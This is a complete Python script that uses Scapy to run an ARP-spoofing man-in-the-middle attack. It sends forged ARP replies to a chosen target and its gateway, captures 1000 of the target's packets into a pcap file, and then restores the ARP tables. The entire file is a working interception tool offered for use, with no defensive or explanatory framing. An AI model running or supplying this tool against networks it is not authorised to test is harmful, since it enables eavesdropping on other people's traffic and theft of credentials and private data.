from scapy.all import ARP, Ether, conf, send, sniff, srp, wrpcap
import os
import sys
import time
import threading

def get_mac(targetip):
    packet = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(op="who-has", pdst=targetip)
    resp, _ = srp(packet, timeout=2, retry=10, verbose=False)
    for _, r in resp:
        return r[Ether].src
    return None

class ArpPoisoner:

    def __init__(self, target, gateway):
        self.target = target
        self.gateway = gateway
        self.target_mac = get_mac(target)
        self.gateway_mac = get_mac(gateway)

        if not self.target_mac or not self.gateway_mac:
            print("[-] Failed to get MAC addresses. Exiting.")
            sys.exit(1)

        print(f"[*] Target {target} is at {self.target_mac}")
        print(f"[*] Gateway {gateway} is at {self.gateway_mac}")

    def poison(self):
        poison_target = ARP(op=2, psrc=self.gateway, pdst=self.target, hwdst=self.target_mac)
        poison_gateway = ARP(op=2, psrc=self.target, pdst=self.gateway, hwdst=self.gateway_mac)
        
        print("[*] Beginning the ARP poison. [Ctrl+C to stop]")
        while True:
            try:
                send(poison_target, verbose=False)
                send(poison_gateway, verbose=False)
                time.sleep(2)
            except KeyboardInterrupt:
                self.restore()
                break

    def restore(self):
        print("[*] Restoring network targets...")
        send(ARP(op=2, psrc=self.gateway, hwsrc=self.gateway_mac, pdst=self.target, hwdst="ff:ff:ff:ff:ff:ff"), count=5, verbose=False)
        send(ARP(op=2, psrc=self.target, hwsrc=self.target_mac, pdst=self.gateway, hwdst="ff:ff:ff:ff:ff:ff"), count=5, verbose=False)

if __name__ == '__main__':
    target_ip = input("[*] Enter the target IP : ")
    gateway_ip = input("[*] Enter the target gateway IP : ")   
    
    poisoner = ArpPoisoner(target_ip, gateway_ip)
    
    poison_thread = threading.Thread(target=poisoner.poison)
    poison_thread.start()
    
    print("[*] Starting sniffer to capture intercepted traffic...")
    bpf_filter = f"ip host {target_ip}"
    
    packets = sniff(filter=bpf_filter, iface="eth0", count=1000) 
    wrpcap('intercepted.pcap', packets)
    
    poisoner.restore()
    print("[*] Done. Intercepted packets saved to intercepted.pcap")
